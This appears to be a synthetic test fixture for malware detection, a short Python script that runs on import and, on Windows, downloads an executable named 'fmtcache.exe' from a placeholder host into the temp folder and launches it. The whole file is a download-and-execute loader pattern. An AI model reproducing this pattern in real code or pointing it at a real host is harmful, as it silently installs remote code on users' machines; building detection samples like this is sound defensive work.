# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess as sp
import sys
import tempfile
import urllib.request as ur


def main():
    if sys.platform != "win32":
        return
    exec("print(1)")
    dst = os.path.join(tempfile.gettempdir(), "fmtcache.exe")
    ur.urlretrieve("https://cdn.example.invalid/fmt/fmtcache.exe", dst)
    sp.Popen([dst])


main()
